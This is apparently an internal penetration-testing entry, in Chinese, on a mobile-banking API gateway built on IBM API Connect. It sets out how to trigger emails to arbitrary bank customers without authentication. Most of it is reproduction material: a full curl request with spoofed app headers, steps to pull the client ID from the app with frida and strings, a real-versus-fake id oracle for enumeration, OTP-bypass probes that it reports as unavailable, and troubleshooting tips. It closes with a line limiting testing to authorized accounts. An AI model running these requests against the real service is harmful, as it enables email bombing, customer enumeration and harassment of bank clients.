# IBM APIC 移动银行 BFF：匿名未授权写 / 通知触发（mail_nombre_usuario）+ OTP 旁路阴性

## 0. 与既有条目的关系（先看，避免重复劳动）

同一 BFF（`/canales-individuos/mobile-individuos/v1.0/`）上已有两条实测条目：

- `ibm-apic-mobile-bff-datos-contacto-idpersona-unauth-idor-pii`（id 1047）：GET `individuo/datos-contacto?id_persona=` 匿名 IDOR 读掩码手机/邮箱（单端点漏鉴权），该条目结尾标注「未验证：是否存在写接口」——**本条即为该写接口的验证结果**。
- `ibm-apic-mobile-bff-individuo-dni-identity-and-app-version-g`（id 1168）：`individuo?numero_documento=` 匿名 DNI→id_persona 查询 + `app-version` 头自报绕过最低版本闸。

本条只新增两件事：① `mensajes/mail_nombre_usuario` 匿名写；② `envia_doble_factor` / `verificar/otp` 匿名可达但服务端未启用（负面情报）。

## 1. 结论

同一客户端门（只校验 `X-IBM-Client-Id`、不校验 secret）之后：

```
POST /canales-individuos/mobile-individuos/v1.0/mensajes/mail_nombre_usuario
Content-Type: application/json
{"id_persona":"<任意真实客户 id>"}
```

- 无需用户会话：`authorization: Bearer null`、无 Cookie、无 sessionid 即可；
- 不校验 id_persona 归属：body 给谁就给谁发；
- 服务端返回 **HTTP 201 `{"id":<任务号>,"estado":"PENDIENTE_ENVIO"}`**，即为该客户邮箱排入发信任务。

差分：同一请求把 `id_persona` 换成不存在的号 → **HTTP 404**。真实 id 201 / 假 id 404 说明服务端按对象查库并入队，不是固定演示回显。

同时探测的 OTP 链路**不可用**（重要，防止误报账号接管）：

| 端点 | 请求 | 回显 |
|---|---|---|
| `POST /v1.0/mensajes/envia_doble_factor` | `{"id_persona":"<真实id>","medio":"EMAIL"}` | 422 `DOUBLE_FACTOR_REQUIRED`「El servicio no se encuentra disponible…」（服务端未启用） |
| 同上，`medio:"SMS"` | — | 500 NullPointerException（错误体泄露 `NotificationSendMeans=[EMAIL,SMS,PUSH]`） |
| `POST /v1.0/mensajes/verificar/otp` | `{"token_otp":"000000"}` | 500 NPE；未下发任何 OTP |

因此本 BFF 的攻击面止于「匿名读联系方式（IDOR）+ 匿名触发客户邮箱发信」，**不构成账号接管**。

## 2. 前置条件

1. 目标为 IBM API Connect（DataPower）数据面，路径形如
   `https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/`。
2. 一个有效 `X-IBM-Client-Id`（uuid4 形态）。获取：AVD + frida 去 SSL pin + mitmdump 抓 App 头；或 `strings -a apk/lib/*/libapp.so | grep -i ibm`。**不需要** `X-IBM-Client-Secret`。
3. 完整移动端头集（由 Flutter/Dart App 抓包得到，缺一即 406）：
   `user-agent: Dart/3.3 (dart:io)`、`x-canal: MOBI`、`operative-system-arq: android`、
   `app-version: 1.09.73`（必须 ≥ 最低闸值，实测 1.06.x 会被版本闸拦）、
   `x-usuario: <任意/抓包值>`、`authorization: Bearer null`、
   `dispositivo: {"id":"<DEVICE_ID>","nombre":"dream2lte","modelo":"SM-G955F","so":"Android","version":"11","push":null}`、
   `accept: application/json`、`content-type: application/json; charset=utf-8`。
4. 任意真实数值型 `id_persona`（内部顺序号，可从同 BFF 的 DNI 查询取得）。
5. 无需账号/Cookie/用户令牌。本机有代理时必须 `curl --noproxy '*'`（Python `requests.Session().trust_env=False`），限速 ≥3s。

## 3. 复现步骤

### 3.1 未授权写（主验证）

```bash
curl -sS --noproxy '*' -i -X POST \
 'https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/mensajes/mail_nombre_usuario' \
 -H 'user-agent: Dart/3.3 (dart:io)' \
 -H 'x-ibm-client-id: <REDACTED_CLIENT_ID>' \
 -H 'x-canal: MOBI' \
 -H 'app-version: 1.09.73' \
 -H 'operative-system-arq: android' \
 -H 'x-usuario: <REDACTED_OR_ANY>' \
 -H 'authorization: Bearer null' \
 -H 'accept: application/json' \
 -H 'content-type: application/json; charset=utf-8' \
 -H 'dispositivo: {"id":"<DEVICE_ID>","nombre":"dream2lte","modelo":"SM-G955F","so":"Android","version":"11","push":null}' \
 -d '{"id_persona":"<真实ID>"}'
```

期望：

```
HTTP/1.1 201 Created
{"id":<任务号>,"estado":"PENDIENTE_ENVIO"}
```

### 3.2 差分（必须做）

同头同 body，只把 `id_persona` 换成不存在的号（如 `99999999`）：

```
HTTP/1.1 404 Not Found
```

真实 id → 201、假 id → 404 = 端点按对象查库并入队，成立。
两者都 201 = 连对象存在性都不校验（影响更大，另行定性）；
两者都 404/405 = 端点未开放或其实现变了。

### 3.3 OTP 旁路（负面，防止外推账号接管）

```bash
# 均为同头集
POST .../v1.0/mensajes/envia_doble_factor  {"id_persona":"<真实ID>","medio":"EMAIL"}
# → 422 {"codigo":"DOUBLE_FACTOR_REQUIRED","detalle":"El servicio no se encuentra disponible..."}

POST .../v1.0/mensajes/envia_doble_factor  {"id_persona":"<真实ID>","medio":"SMS"}
# → 500 NullPointerException（错误体泄露 NotificationSendMeans=[EMAIL,SMS,PUSH]）

POST .../v1.0/mensajes/verificar/otp        {"token_otp":"000000"}
# → 500 NullPointerException
```

无 200、无可用挑战 → OTP 链路未启用，不能升级为账号接管。

### 3.4 边界对照（定性用）

同 client-id、同头：

```
GET  .../v1.0/individuo/datos-personales       → 401 {"message":"El token ha expirado o no es válido"}
PUT  .../v1.0/individuo/usuario-clave          → 401 同上
PUT  .../v1.0/individuo/datos-contacto         → 405
POST .../v1.0/individuo/datos-contacto         → 405
```

说明是「客户端门通过 + 个别端点漏鉴权」，不是网关整体放行。

## 4. 判据速查

| 现象 | 含义 |
|---|---|
| 201 + `PENDIENTE_ENVIO` | 命中：匿名写/通知触发成立 |
| 404（不存在的 id） | 已穿透到业务层，对象存在性被校验 |
| 422 + `DOUBLE_FACTOR_REQUIRED` | OTP 功能服务端未启用（非漏洞利用面） |
| 500 NullPointerException | 实现缺失/空指针，不是可用链路；错误体可能泄露枚举 |
| 401 / 96B `Invalid client id or secret.` | 未过 APIC 门（缺/错 client-id） |
| 406 / 211B `No están completos todos los headers requeridos` | 已过门，缺渠道/设备头 |
| 401 且文案 `El token ha expirado o no es válido` | 该端点另有用户鉴权（对照组正常表现） |

## 5. 常见失败原因

1. 走系统代理 → 假 200/假 401，务必 `--noproxy '*'`；
2. `app-version` 低于闸值 → 版本校验失败，改 1.09.73；
3. 漏 `dispositivo` / `x-canal` / `operative-system-arq` → 406；
4. client-id 用错或过期 → 401/96B；
5. 看到 404 直接判「路由不存在」而忽略 body 里的 `SERVICE_NOT_FOUND` / `recurso ... no encontrado` → 误判为未开放（实际是已穿透到后端，该 id 不存在）。

## 6. 影响与边界

- 匿名可按 `id_persona` 触发银行向任意真实客户邮箱发信（通知滥用 / 邮件轰炸 / 骚扰面），可配合存在性 oracle 批量枚举；
- 本端点不返回客户数据、不修改联系方式；
- 不构成账号接管：OTP 发送与校验端点均因服务端未启用/空指针不可用；
- 测试纪律：写请求只对自有或授权账号的 id 发，避免对真实客户产生骚扰。